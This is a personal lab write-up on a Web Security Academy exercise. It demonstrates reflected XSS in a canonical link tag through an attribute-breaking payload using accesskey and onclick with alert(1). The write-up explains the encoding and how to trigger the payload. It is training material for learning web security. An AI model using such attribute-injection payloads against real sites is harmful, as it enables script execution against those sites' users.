## Lab 17 : Reflected XSS in canonical link tag

First I inspected the site saw the `canonical` is stored in the `<link>` tag.

<img width="800" height="730" alt="link-tag-pic" src="https://github.com/user-attachments/assets/c3c7bf46-da65-4288-8b55-1ad294e12d02" />

Then I searched a string by adding `?` :
```http
https://0a9b006a04007cf7809e03aa00a90018.web-security-academy.net/?hello
```

It also got stored in the `href` :
```http
<link rel="canonical" href="https://0a9b006a04007cf7809e03aa00a90018.web-security-academy.net/?hello">
```

Saw the solution of the lab , it used a special attribute `accesskey`, the payload is :
```http
https://YOUR-LAB-ID.web-security-academy.net/?%27accesskey=%27x%27onclick=%27alert(1)
```

Decoded payload is : `'accesskey='x'onclick='alert(1)`

- The site wraps the input in single quotes inside the `href` value, so `%27` (`'`) closes that attribute early.
- `accesskey='x'` then gets parsed as a brand-new attribute on the `<link>` element.
- `onclick='alert(1)'` adds a click handler.
- Angle brackets (`< >`) are HTML-encoded by the site, so we can't close the tag or inject a new element.

After hitting enter lab solved and saw how it stored:
```http
<link rel="canonical" href="https://0a9b006a04007cf7809e03aa00a90018.web-security-academy.net/?" accesskey="x" onclick="alert(1)">
```
In chrome press:

- On Windows: ALT+SHIFT+X
- On MacOS: CTRL+ALT+X
- On Linux: Alt+X  
To see the alert trigger.
